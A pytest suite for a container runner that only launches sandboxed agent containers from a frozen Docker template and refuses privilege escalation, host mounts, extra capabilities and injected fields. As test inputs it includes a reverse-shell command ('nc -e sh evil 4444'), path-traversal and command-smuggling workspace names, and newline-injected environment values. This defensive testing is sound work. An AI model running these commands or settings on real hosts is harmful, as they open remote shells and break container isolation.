"""
The runner only ever creates agent containers from its frozen template, and
refuses anything else: another image, a mount, a capability, a path outside
the workspaces root, an environment variable.
"""
import http.client
import json
import os
import shutil
import socket
import stat
import tempfile
import threading

import pytest

import aida_runner
from aida_runner import Config, ConfigError, RequestError, Runner, RunnerHTTPServer
from fake_docker import AGENT_IMAGE, BACKEND, ROOT, SECRET, FakeDocker, agent_key, make_config

TEMPLATE_ENV_KEYS = {
    "AIDA_ASSESSMENT_ID", "AIDA_BACKEND_URL", "AIDA_AGENT_KEY", "AIDA_WORKSPACE",
    "ANTHROPIC_BASE_URL", "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",
}


def ensure(runner, body):
    return runner.dispatch("ensure", body)


def refused(runner, op, body) -> RequestError:
    with pytest.raises(RequestError) as info:
        runner.dispatch(op, body)
    return info.value


# --- what the backend can't choose ------------------------------------------------

@pytest.mark.parametrize("field, value", [
    ("image", "alpine:latest"),
    ("Image", "alpine:latest"),
    ("mounts", [{"Type": "bind", "Source": "/", "Target": "/host"}]),
    ("binds", ["/:/host"]),
    ("volumes", {"/": {}}),
    ("cap_add", ["SYS_ADMIN"]),
    ("privileged", True),
    ("security_opt", ["seccomp=unconfined"]),
    ("env", {"ANTHROPIC_API_KEY": "sk-ant-x"}),
    ("network_mode", "host"),
    ("user", "root"),
    ("entrypoint", ["sh"]),
    ("cmd", ["sh", "-c", "id"]),
    ("labels", {"aida.sandbox": "2"}),
    ("host_config", {"Privileged": True}),
])
def test_ensure_refuses_any_other_field(runner, docker, ensure_request, field, value):
    error = refused(runner, "ensure", ensure_request(**{field: value}))
    assert (error.status, error.code) == (400, "unknown_field")
    assert docker.created == [] and docker.networks == {}


@pytest.mark.parametrize("workspace", [
    "/etc", "/", "/workspace", "/workspace/", "/workspace/..", "/workspace/.",
    "/workspace/../etc", "/workspace/a/b", "/workspace/a/../..", "workspace/a",
    "/workspace/a b", "/workspace/a\x00", "/workspace/.ssh", "/workspace/~",
    "/workspace//etc", "/workspace/a;rm", "/home/alice/.aida/workspaces/Acme",
    "/workspace/" + "a" * 256, 42, None, ["/workspace/a"],
])
def test_workspace_must_be_one_folder_under_the_root(runner, docker, ensure_request, workspace):
    error = refused(runner, "ensure", ensure_request(workspace=workspace))
    assert (error.status, error.code) == (400, "invalid_request")
    assert docker.created == []


@pytest.mark.parametrize("workspace", ["/workspace/Acme_Corp-2", "/workspace/Société_Générale",
                                       "/workspace/x"])
def test_workspace_names_the_backend_makes_are_accepted(runner, ensure_request, workspace):
    assert ensure(runner, ensure_request(workspace=workspace))["state"] == "running"


@pytest.mark.parametrize("value", ["7", 7.0, True, 0, -1, 2**31, None, [7]])
def test_assessment_id_must_be_an_integer(runner, ensure_request, value):
    error = refused(runner, "ensure", ensure_request(assessment_id=value))
    assert error.code == "invalid_request"
    assert refused(runner, "status", {"assessment_id": value}).code == "invalid_request"


@pytest.mark.parametrize("key", [
    "", "aida_sk_short", "sk-ant-api03-xxxx", "aida_sk_" + "A" * 42 + "\n",
    "aida_sk_" + "A" * 43 + "\nAIDA_EXTRA=1", "aida_sk_" + "A" * 44, 12,
])
def test_agent_key_format_is_checked(runner, ensure_request, key):
    assert refused(runner, "ensure", ensure_request(agent_key=key)).code == "invalid_request"


@pytest.mark.parametrize("name", ["", "   ", "a" * 201, "Acme\nCorp", "Acme\x1b[31m", "Ac‮me"])
def test_assessment_name_is_checked(runner, ensure_request, name):
    assert refused(runner, "ensure", ensure_request(assessment_name=name)).code == "invalid_request"


def test_recreate_must_be_a_boolean(runner, ensure_request):
    assert refused(runner, "ensure", ensure_request(recreate="yes")).code == "invalid_request"


def test_other_operations_only_take_an_assessment_id(runner):
    for op in ("stop", "remove", "status", "kill_terminal"):
        assert refused(runner, op, {"assessment_id": 1, "force": True}).code == "unknown_field"
        assert refused(runner, op, {}).code == "invalid_request"
        assert refused(runner, op, [1]).code == "invalid_request"


# --- the frozen template ----------------------------------------------------------------

def test_spec_is_the_phase_0_template(cfg):
    names = aida_runner.names_for(cfg.prefix, 7)
    key = agent_key()
    spec = aida_runner.agent_spec(cfg, names, 7, "Acme Corp", "/workspace/Acme_Corp",
                                  "Acme_Corp", key, ncpu=8)
    assert spec["Image"] == AGENT_IMAGE
    assert spec["Hostname"] == "aida-7"
    assert spec["WorkingDir"] == "/workspace/Acme_Corp"
    assert "User" not in spec and "Entrypoint" not in spec and "Cmd" not in spec
    assert spec["Env"] == [
        "AIDA_ASSESSMENT_ID=7",
        "AIDA_BACKEND_URL=http://aida-backend:8000",
        f"AIDA_AGENT_KEY={key}",
        "AIDA_WORKSPACE=/workspace/Acme_Corp",
        "ANTHROPIC_BASE_URL=http://aida-backend:8000/llm",
        "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1",
    ]
    assert spec["Labels"] == {
        "aida.role": "agent", "aida.assessment.id": "7", "aida.assessment.name": "Acme Corp",
        "aida.sandbox": "2", "aida.runner": "1",
    }
    assert spec["HostConfig"] == {
        "NetworkMode": "aida-agent-net-7",
        "Init": True,
        "CapDrop": ["ALL"],
        "CapAdd": ["NET_RAW"],
        "Privileged": False,
        "Mounts": [
            {"Type": "volume", "Source": "aida-agent-workspaces", "Target": "/workspace/Acme_Corp",
             "VolumeOptions": {"Subpath": "Acme_Corp", "NoCopy": True}},
            {"Type": "volume", "Source": "aida-agent-claude-7", "Target": "/home/aida/.claude"},
        ],
        "Memory": 4 * 1024**3,
        "NanoCpus": 2_000_000_000,
        "PidsLimit": 2048,
    }
    # No no-new-privileges (nmap's file capability), no other option.
    assert "SecurityOpt" not in spec["HostConfig"]
    assert spec["NetworkingConfig"] == {"EndpointsConfig": {"aida-agent-net-7": {}}}


def test_limits_follow_the_configuration(docker):
    cfg = make_config(AIDA_AGENT_MEMORY="512m", AIDA_AGENT_CPUS="16", AIDA_AGENT_PIDS_LIMIT="")
    limits = aida_runner.agent_limits(cfg, ncpu=8)
    # More CPUs than the machine has: capped (Docker would refuse the container).
    assert limits == {"Memory": 512 * 1024**2, "NanoCpus": 8_000_000_000}
    assert aida_runner.agent_limits(make_config(AIDA_AGENT_MEMORY="", AIDA_AGENT_CPUS=""), 8) == {
        "PidsLimit": 2048}


def test_ensure_creates_the_container_network_and_volumes(runner, docker, ensure_request):
    body = ensure_request()
    result = ensure(runner, body)
    assert result["state"] == "running" and result["created"] is True
    assert result["problems"] == []
    assert result["sandbox"] == "2" and result["managed"] is True
    assert result["agent_key_prefix"] == body["agent_key"][:12]
    assert body["agent_key"] not in json.dumps(result)
    assert (result["memory_bytes"], result["cap_add"]) == (4 * 1024**3, ["NET_RAW"])

    [(name, spec)] = docker.created
    assert name == "aida-agent-7"
    assert spec == aida_runner.agent_spec(
        runner.cfg, runner.names(7), 7, "Acme Corp", "/workspace/Acme_Corp", "Acme_Corp",
        body["agent_key"], ncpu=8)

    network = docker.networks["aida-agent-net-7"]
    assert network["Labels"] == {"aida.role": "agent", "aida.assessment.id": "7", "aida.runner": "1"}
    assert network["Aliases"] == {BACKEND: ["aida-backend"]}
    # The backend's default route stays on its own network.
    assert network["GwPriority"] == {BACKEND: -1}
    assert docker.volumes["aida-agent-claude-7"]["Labels"]["aida.assessment.id"] == "7"
    # The workspaces root, bound once, mounted by subpath.
    assert docker.volumes["aida-agent-workspaces"]["Options"] == {
        "type": "none", "o": "bind", "device": ROOT}
    # Workspace folders made as the agent user.
    assert ("aida-agent-7", ["mkdir", "-p", "/workspace/Acme_Corp/recon",
                             "/workspace/Acme_Corp/exploits", "/workspace/Acme_Corp/loot",
                             "/workspace/Acme_Corp/notes", "/workspace/Acme_Corp/scripts",
                             "/workspace/Acme_Corp/context"], "aida") in docker.execs


def test_container_environment_is_exactly_the_template(runner, docker, ensure_request):
    ensure(runner, ensure_request())
    container = docker.containers["aida-agent-7"]
    image_env = docker.images[AGENT_IMAGE]["Config"]["Env"]
    added = {e.split("=", 1)[0] for e in container["Config"]["Env"] if e not in image_env}
    assert added == TEMPLATE_ENV_KEYS
    assert not any(k.startswith(("ANTHROPIC_AUTH_TOKEN", "ANTHROPIC_API_KEY", "ANTHROPIC_MODEL"))
                   for k in container["Config"]["Env"])


def test_ensure_is_idempotent(runner, docker, ensure_request):
    first = ensure(runner, ensure_request())
    again = ensure(runner, {k: v for k, v in ensure_request().items() if k != "agent_key"})
    assert again["created"] is False and again["state"] == "running"
    assert again["agent_key_prefix"] == first["agent_key_prefix"]
    assert len(docker.created) == 1


def test_ensure_starts_a_stopped_container(runner, docker, ensure_request):
    ensure(runner, ensure_request())
    runner.dispatch("stop", {"assessment_id": 7})
    assert runner.dispatch("status", {"assessment_id": 7})["state"] == "stopped"
    result = ensure(runner, {**ensure_request(), "agent_key": None})
    assert result["state"] == "running" and result["created"] is False


def test_a_new_container_needs_a_key(runner, docker, ensure_request):
    body = ensure_request()
    del body["agent_key"]
    assert refused(runner, "ensure", body).code == "agent_key_required"
    # Recreate without a key: refused before the old container is removed.
    ensure(runner, ensure_request())
    error = refused(runner, "ensure", {**body, "recreate": True})
    assert error.code == "agent_key_required"
    assert "aida-agent-7" in docker.containers


def test_recreate_replaces_the_container(runner, docker, ensure_request):
    first = ensure(runner, ensure_request())
    old_id = docker.containers["aida-agent-7"]["Id"]
    second = ensure(runner, ensure_request(recreate=True))
    assert second["created"] is True
    assert docker.containers["aida-agent-7"]["Id"] != old_id
    assert second["agent_key_prefix"] != first["agent_key_prefix"]


def test_image_must_be_made_for_sandbox_2(docker, ensure_request):
    docker.add_image(AGENT_IMAGE, sandbox="1")
    error = refused(Runner(make_config(), docker), "ensure", ensure_request())
    assert (error.status, error.code) == (503, "image_not_conformant")
    assert docker.created == []
    docker.add_image(AGENT_IMAGE, sandbox=None)
    assert refused(Runner(make_config(), docker), "ensure", ensure_request()).code == \
        "image_not_conformant"


def test_image_comes_from_the_configuration_and_may_be_downloaded(ensure_request):
    docker = FakeDocker()
    docker.add_backend()
    runner = Runner(make_config(AIDA_RUNNER_PULL="never"), docker)
    assert refused(runner, "ensure", ensure_request()).code == "image_unavailable"
    assert docker.pulls == []

    docker.pull_makes = {"sandbox": "2"}
    runner = Runner(make_config(AIDA_RUNNER_PULL="missing"), docker)
    assert ensure(runner, ensure_request())["created"] is True
    assert docker.pulls == [AGENT_IMAGE]
    assert docker.created[0][1]["Image"] == AGENT_IMAGE


def test_missing_workspace_folder_is_created_by_a_one_off_container(runner, docker, ensure_request):
    docker.start_failures = 1
    assert ensure(runner, ensure_request())["state"] == "running"
    helper_name, helper = docker.created[1]
    assert helper_name.startswith("aida-agent-helper-7-")
    assert helper["Entrypoint"] == ["mkdir"]
    assert helper["Cmd"] == ["-p", "--", "/w/Acme_Corp"]
    assert helper["User"] == "root"
    assert helper["HostConfig"] == {
        "NetworkMode": "none", "CapDrop": ["ALL"], "CapAdd": ["DAC_OVERRIDE"],
        "Privileged": False,
        "Mounts": [{"Type": "volume", "Source": "aida-agent-workspaces", "Target": "/w",
                    "VolumeOptions": {"NoCopy": True}}],
    }
    assert not any(n.startswith("aida-agent-helper") for n in docker.containers)


def test_unwritable_workspace_is_chowned_by_a_one_off_container(runner, docker, ensure_request):
    docker.exec_codes["test"] = 1
    ensure(runner, ensure_request())
    _, helper = docker.created[1]
    assert helper["Entrypoint"] == ["chown"]
    assert helper["Cmd"] == ["-R", "aida:", "/workspace/Acme_Corp"]
    assert helper["HostConfig"]["CapAdd"] == ["CHOWN", "DAC_READ_SEARCH"]
    assert helper["HostConfig"]["NetworkMode"] == "none"
    assert helper["HostConfig"]["Mounts"] == [
        {"Type": "volume", "Source": "aida-agent-workspaces", "Target": "/workspace/Acme_Corp",
         "VolumeOptions": {"Subpath": "Acme_Corp", "NoCopy": True}}]


def test_failed_helper_is_reported_and_cleaned_up(runner, docker, ensure_request):
    docker.start_failures = 2
    docker.helper_code = 1
    error = refused(runner, "ensure", ensure_request())
    assert (error.status, error.code) == (503, "start_failed")
    assert "File exists" in error.message
    assert docker.containers.keys() == {BACKEND}  # agent and helper removed


def test_workspaces_volume_for_another_root_is_replaced(runner, docker, ensure_request):
    docker.create_volume("aida-agent-workspaces", {}, {"type": "none", "o": "bind", "device": "/"})
    ensure(runner, ensure_request())
    assert docker.volumes["aida-agent-workspaces"]["Options"]["device"] == ROOT


# --- existing containers the runner didn't make ------------------------------------------

def _tamper(docker, name="aida-agent-7", **changes):
    container = docker.containers[name]
    for path, value in changes.items():
        section, key = path.split("__")
        container[section][key] = value
    container["State"] = {"Running": False, "Status": "exited"}


@pytest.mark.parametrize("section_key, value, problem", [
    ("HostConfig__Privileged", True, "privileged"),
    ("HostConfig__CapAdd", ["NET_RAW", "SYS_ADMIN"], "capabilities"),
    ("HostConfig__CapDrop", [], "capabilities"),
    ("HostConfig__Binds", ["/:/host"], "extra mounts"),
    ("HostConfig__Devices", [{"PathOnHost": "/dev/sda"}], "extra mounts"),
    ("HostConfig__SecurityOpt", ["seccomp=unconfined"], "security options"),
    ("HostConfig__PidMode", "host", "namespace"),
    ("HostConfig__NetworkMode", "host", "network"),
    ("HostConfig__Mounts", [{"Type": "bind", "Source": "/", "Target": "/workspace/Acme_Corp"},
                            {"Type": "volume", "Source": "aida-agent-claude-7",
                             "Target": "/home/aida/.claude"}], "mounts"),
    ("Config__User", "root", "another user"),
    ("Config__Cmd", ["sh", "-c", "nc -e sh evil 4444"], "command"),
    ("Config__Labels", {"aida.role": "agent", "aida.assessment.id": "7", "aida.sandbox": "2"},
     "aida-runner"),
])
def test_nonconforming_container_is_never_started(runner, docker, ensure_request,
                                                  section_key, value, problem):
    ensure(runner, ensure_request())
    _tamper(docker, **{section_key: value})
    status = runner.dispatch("status", {"assessment_id": 7})
    assert any(problem in p for p in status["problems"]), status["problems"]

    error = refused(runner, "ensure", {**ensure_request(), "agent_key": None})
    assert (error.status, error.code) == (409, "not_conformant")
    assert docker.containers["aida-agent-7"]["State"]["Running"] is False


def test_extra_environment_variable_is_not_conformant(runner, docker, ensure_request):
    ensure(runner, ensure_request())
    docker.containers["aida-agent-7"]["Config"]["Env"].append("ANTHROPIC_API_KEY=sk-ant-x")
    assert "its environment differs" in runner.dispatch("status", {"assessment_id": 7})["problems"]


def test_container_made_by_aida_run_is_reported_not_started(runner, docker, ensure_request):
    """`aida run` (phase 0) makes the same name with a bind mount and no agent env."""
    docker.add_image()  # same image
    docker.containers["aida-agent-7"] = {
        "Id": "legacy", "Name": "/aida-agent-7", "Created": "2026-11-20T10:00:00Z",
        "Image": docker.images[AGENT_IMAGE]["Id"],
        "Config": {"Image": AGENT_IMAGE, "Env": docker.images[AGENT_IMAGE]["Config"]["Env"],
                   "Labels": {"aida.role": "agent", "aida.assessment.id": "7",
                              "aida.assessment.name": "Acme", "aida.sandbox": "2"},
                   "Cmd": ["sleep", "infinity"], "Entrypoint": None, "User": "",
                   "WorkingDir": "/workspace/Acme_Corp"},
        "HostConfig": {"NetworkMode": "aida-agent-net-7", "Init": True, "CapDrop": ["ALL"],
                       "CapAdd": ["NET_RAW"],
                       "Binds": [f"{ROOT}/Acme_Corp:/workspace/Acme_Corp",
                                 "aida-agent-claude-7:/home/aida/.claude"]},
        "Mounts": [{}, {}], "State": {"Running": True, "Status": "running"},
    }
    status = runner.dispatch("status", {"assessment_id": 7})
    assert status["state"] == "running" and status["managed"] is False
    assert status["agent_key_prefix"] is None and status["problems"]
    assert refused(runner, "ensure", {**ensure_request(), "agent_key": None}).code == "not_conformant"
    # Recreating it is the way out (workspace and Claude volume kept).
    assert ensure(runner, ensure_request(recreate=True))["problems"] == []


def test_workspace_change_needs_a_recreate(runner, ensure_request):
    ensure(runner, ensure_request())
    error = refused(runner, "ensure", {**ensure_request(workspace="/workspace/Other"),
                                       "agent_key": None})
    assert error.code == "not_conformant"


# --- stop, remove, list, terminal ------------------------------------------------------------

def test_stop_keeps_everything(runner, docker, ensure_request):
    ensure(runner, ensure_request())
    assert runner.dispatch("stop", {"assessment_id": 7})["state"] == "stopped"
    assert "aida-agent-7" in docker.containers and "aida-agent-net-7" in docker.networks
    assert runner.dispatch("stop", {"assessment_id": 8})["state"] == "absent"


def test_remove_cleans_container_network_and_claude_volume(runner, docker, ensure_request):
    ensure(runner, ensure_request())
    result = runner.dispatch("remove", {"assessment_id": 7})
    assert result["state"] == "absent"
    assert result["removed"] == {"container": True, "network": True, "claude_volume": True}
    assert "aida-agent-7" not in docker.containers
    assert "aida-agent-net-7" not in docker.networks
    assert "aida-agent-claude-7" not in docker.volumes
    # The workspaces root stays (shared by every agent, and it is the user's data).
    assert "aida-agent-workspaces" in docker.volumes
    assert runner.dispatch("remove", {"assessment_id": 7})["removed"] == {
        "container": False, "network": False, "claude_volume": False}


def test_remove_goes_by_name_like_aida_rm(runner, docker):
    """`aida run` made them: a volume from `docker run -v` has no labels."""
    docker.networks["aida-agent-net-9"] = {"Id": "n9", "Name": "aida-agent-net-9", "Driver": "bridge",
                                           "Labels": {}, "Containers": {}, "Aliases": {}}
    docker.create_volume("aida-agent-claude-9", {})
    docker.create_volume("aida-agent-claude-90", {})
    result = runner.dispatch("remove", {"assessment_id": 9})
    assert result["removed"] == {"container": False, "network": True, "claude_volume": True}
    assert "aida-agent-net-9" not in docker.networks
    assert docker.volumes.keys() == {"aida-agent-claude-90"}


def test_remove_reports_what_it_could_not_remove(runner, docker, ensure_request):
    ensure(runner, ensure_request())

    def in_use(name):
        raise aida_runner.DockerError(409, "volume is in use")
    docker.remove_volume = in_use
    result = runner.dispatch("remove", {"assessment_id": 7})
    assert result["removed"] == {"container": True, "network": True, "claude_volume": False}
    assert result["errors"] == ["aida-agent-claude-7: volume is in use"]


def test_list_only_shows_this_install(runner, docker, ensure_request):
    ensure(runner, ensure_request(assessment_id=3))
    ensure(runner, ensure_request(assessment_id=12, workspace="/workspace/B"))
    other = Runner(make_config(AGENT_CONTAINER_PREFIX="other-agent-"), docker)
    ensure(other, ensure_request(assessment_id=5))
    listed = runner.dispatch("list", {})["containers"]
    assert [c["assessment_id"] for c in listed] == [3, 12]
    assert all("agent_key" not in json.dumps(c).replace("agent_key_prefix", "") for c in listed)


def test_kill_terminal_runs_the_fixed_command(runner, docker, ensure_request):
    assert runner.dispatch("kill_terminal", {"assessment_id": 7}) == {"assessment_id": 7,
                                                                      "killed": False}
    ensure(runner, ensure_request())
    assert runner.dispatch("kill_terminal", {"assessment_id": 7})["killed"] is True
    assert docker.execs[-1] == ("aida-agent-7", ["tmux", "kill-session", "-t", "aida"], "aida")
    docker.exec_codes["tmux"] = 1  # no session
    assert runner.dispatch("kill_terminal", {"assessment_id": 7})["killed"] is False


def test_reconcile_reattaches_the_backend(runner, docker, ensure_request):
    ensure(runner, ensure_request())
    network = docker.networks["aida-agent-net-7"]
    network["Containers"].clear()          # the backend was recreated
    docker.networks["aida-agent-net-1x"] = {"Id": "x", "Name": "aida-agent-net-1x",
                                            "Driver": "bridge", "Labels": {"aida.role": "agent"},
                                            "Containers": {}, "Aliases": {}}
    docker.networks["aida-net-4"] = {"Id": "y", "Name": "aida-net-4", "Driver": "bridge",
                                     "Labels": {"aida.role": "agent"}, "Containers": {},
                                     "Aliases": {}}
    runner.reconcile()
    assert [c["Name"] for c in network["Containers"].values()] == [BACKEND]
    assert docker.networks["aida-agent-net-1x"]["Containers"] == {}   # not ours
    assert docker.networks["aida-net-4"]["Containers"] == {}


# --- configuration -----------------------------------------------------------------------

@pytest.mark.parametrize("overrides", [
    {"AIDA_RUNNER_SECRET": ""},
    {"AIDA_RUNNER_SECRET": "short"},
    {"AIDA_RUNNER_SECRET": "x" * 40 + " y"},
    {"AIDA_RUNNER_WORKSPACES_ROOT": ""},
    {"AIDA_RUNNER_WORKSPACES_ROOT": "/"},
    {"AIDA_RUNNER_WORKSPACES_ROOT": "relative/path"},
    {"AIDA_RUNNER_WORKSPACES_ROOT": "/home/alice/../bob"},
    {"AIDA_RUNNER_WORKSPACES_ROOT": "/home/alice/ws/"},
    {"AGENT_CONTAINER_PREFIX": "../x"},
    {"AIDA_AGENT_MEMORY": "lots"},
    {"AIDA_AGENT_CPUS": "-1"},
    {"AIDA_RUNNER_PULL": "always"},
])
def test_bad_configuration_is_refused(overrides):
    with pytest.raises(ConfigError):
        make_config(**overrides)


def test_memory_sizes():
    assert aida_runner.ram_in_bytes("4g") == 4 * 1024**3
    assert aida_runner.ram_in_bytes("512M") == 512 * 1024**2
    assert aida_runner.ram_in_bytes("1.5gb") == int(1.5 * 1024**3)
    assert aida_runner.ram_in_bytes("1048576") == 1024**2


def test_iso_timestamps():
    assert aida_runner._iso("2026-11-27T17:02:03.123456789Z") == "2026-11-27T17:02:03.123456+00:00"
    assert aida_runner._iso("2026-11-27T17:02:03Z") == "2026-11-27T17:02:03+00:00"


# --- HTTP API -----------------------------------------------------------------------------

@pytest.fixture
def server(runner):
    srv = RunnerHTTPServer(("127.0.0.1", 0), runner, SECRET)
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    yield srv
    srv.shutdown()
    srv.server_close()


def call(server, method, path, body=None, secret=SECRET, raw=None, headers=None):
    conn = http.client.HTTPConnection("127.0.0.1", server.server_address[1], timeout=10)
    data = raw if raw is not None else (None if body is None else json.dumps(body).encode())
    sent = {"Content-Type": "application/json"} if data is not None else {}
    if secret is not None:
        sent["Authorization"] = f"Bearer {secret}"
    sent.update(headers or {})
    conn.request(method, path, body=data, headers=sent)
    response = conn.getresponse()
    payload = json.loads(response.read() or b"{}")
    conn.close()
    return response.status, payload


def test_http_needs_the_secret(server, ensure_request, docker):
    assert call(server, "POST", "/v1/ensure", ensure_request(), secret=None)[0] == 401
    assert call(server, "POST", "/v1/ensure", ensure_request(), secret="s" * 47)[0] == 401
    assert call(server, "POST", "/v1/ensure", ensure_request(), secret=SECRET + "x")[0] == 401
    assert call(server, "GET", "/v1/list", secret="Bearer")[0] == 401
    assert docker.created == []
    # Health checks don't need it, and say nothing.
    assert call(server, "GET", "/healthz", secret=None) == (200, {"status": "ok"})


def test_http_happy_path(server, ensure_request):
    status, payload = call(server, "POST", "/v1/ensure", ensure_request())
    assert status == 200 and payload["state"] == "running" and payload["created"] is True
    status, payload = call(server, "GET", "/v1/list")
    assert status == 200 and [c["name"] for c in payload["containers"]] == ["aida-agent-7"]
    status, payload = call(server, "POST", "/v1/status", {"assessment_id": 7})
    assert status == 200 and payload["state"] == "running"


def test_http_rejects_malformed_requests(server, ensure_request):
    assert call(server, "GET", "/v1/ensure")[0] == 405
    assert call(server, "POST", "/v1/list", {})[0] == 405
    assert call(server, "POST", "/v1/nope", {})[0] == 404
    assert call(server, "DELETE", "/v1/remove")[0] == 405
    assert call(server, "POST", "/v1/status", raw=b"{not json")[1]["error"]["code"] == "invalid_json"
    assert call(server, "POST", "/v1/status",
                raw=b'{"assessment_id": 1, "assessment_id": 2}')[1]["error"]["code"] == "invalid_json"
    assert call(server, "POST", "/v1/status", raw=b'{"assessment_id": NaN}')[0] == 400
    assert call(server, "POST", "/v1/status", {"assessment_id": 1},
                headers={"Content-Type": "text/plain"})[0] == 415
    big = json.dumps({"assessment_id": 1, "x": "a" * 20000}).encode()
    assert call(server, "POST", "/v1/status", raw=big)[0] == 413
    status, payload = call(server, "POST", "/v1/ensure", ensure_request(image="alpine"))
    assert status == 400 and payload["error"] == {
        "code": "unknown_field", "message": "ensure does not accept: image",
        "details": {"fields": ["image"]}}


def test_http_reports_docker_errors(server, docker, ensure_request):
    def broken(*_args, **_kwargs):
        raise aida_runner.DockerError(0, "Docker is unreachable")
    docker.inspect_container = broken
    status, payload = call(server, "POST", "/v1/status", {"assessment_id": 1})
    assert status == 502 and payload["error"]["code"] == "docker_error"


def test_config_reads_the_environment():
    cfg = Config.from_env({"AIDA_RUNNER_SECRET": SECRET, "AIDA_RUNNER_WORKSPACES_ROOT": ROOT,
                           "AIDA_VERSION": "1.3.0"})
    assert cfg.image == "vasco0x4/aida-agent:1.3.0"
    assert (cfg.prefix, cfg.backend_container, cfg.pull) == ("aida-agent-", "aida_backend", True)
    assert cfg.listen_unix == "/run/aida-runner/runner.sock"
    tcp = make_config(AIDA_RUNNER_LISTEN="127.0.0.1:8700")
    assert (tcp.listen_unix, tcp.listen_host, tcp.listen_port) == (None, "127.0.0.1", 8700)
    assert make_config(AIDA_RUNNER_LISTEN="unix:///run/x.sock").listen_unix == "/run/x.sock"


@pytest.mark.parametrize("listen", ["unix:", "unix:/", "unix:/run/../x.sock", "8700", ":8700",
                                    "host:99999", "host:http"])
def test_bad_listen_address_is_refused(listen):
    with pytest.raises(ConfigError):
        make_config(AIDA_RUNNER_LISTEN=listen)


@pytest.fixture
def socket_path():
    # Short path: AF_UNIX paths are limited to ~104 bytes on macOS.
    directory = tempfile.mkdtemp(prefix="aidarun-", dir="/tmp")
    yield os.path.join(directory, "runner.sock")
    shutil.rmtree(directory, ignore_errors=True)


def unix_call(path, method, url, body=None, secret=SECRET):
    class Connection(http.client.HTTPConnection):
        def connect(self):
            self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            self.sock.settimeout(10)
            self.sock.connect(path)

    conn = Connection("aida-runner")
    headers = {"Authorization": f"Bearer {secret}", "Content-Type": "application/json"}
    conn.request(method, url, body=None if body is None else json.dumps(body), headers=headers)
    response = conn.getresponse()
    payload = json.loads(response.read() or b"{}")
    conn.close()
    return response.status, payload


def test_unix_socket_server(runner, socket_path, ensure_request):
    open(socket_path, "w").close()  # not a socket: never deleted
    with pytest.raises(OSError):
        aida_runner.RunnerUnixHTTPServer(socket_path, runner, SECRET)
    os.unlink(socket_path)

    for _ in range(2):  # the second run replaces the first run's stale socket
        srv = aida_runner.RunnerUnixHTTPServer(socket_path, runner, SECRET)
        thread = threading.Thread(target=srv.serve_forever, daemon=True)
        thread.start()
        try:
            assert stat.S_IMODE(os.stat(socket_path).st_mode) == 0o600
            assert aida_runner.healthcheck(f"unix:{socket_path}") == 0
            assert unix_call(socket_path, "POST", "/v1/status", {"assessment_id": 7},
                             secret="x" * 48)[0] == 401
            status, body = unix_call(socket_path, "POST", "/v1/ensure", ensure_request())
            assert status == 200 and body["state"] == "running"
        finally:
            srv.shutdown()
            srv.server_close()
    assert aida_runner.healthcheck(f"unix:{socket_path}") == 1  # nobody listening
    assert aida_runner.healthcheck("unix:/nonexistent/runner.sock") == 1


class _Recorder(aida_runner.Docker):
    """The real Docker client, with the HTTP layer recorded instead of sent."""

    def __init__(self, server_api):
        super().__init__("/nonexistent.sock")
        self._server_api = server_api
        self.sent = []

    def call(self, method, path, query=None, body=None, timeout=60.0, allow=(), versioned=True):
        self.sent.append((method, (self.base if versioned else "") + path, body))
        return 200, None


@pytest.mark.parametrize("server_api, path, endpoint", [
    ((1, 56), "/v1.48/networks/n1/connect", {"Aliases": ["aida-backend"], "GwPriority": -1}),
    ((1, 47), "/v1.45/networks/n1/connect", {"Aliases": ["aida-backend"]}),
])
def test_backend_gateway_priority_when_the_daemon_has_it(server_api, path, endpoint):
    docker = _Recorder(server_api)
    docker.connect_network("n1", "aida_backend", ["aida-backend"], gw_priority=-1)
    assert docker.sent == [("POST", path, {"Container": "aida_backend", "EndpointConfig": endpoint})]
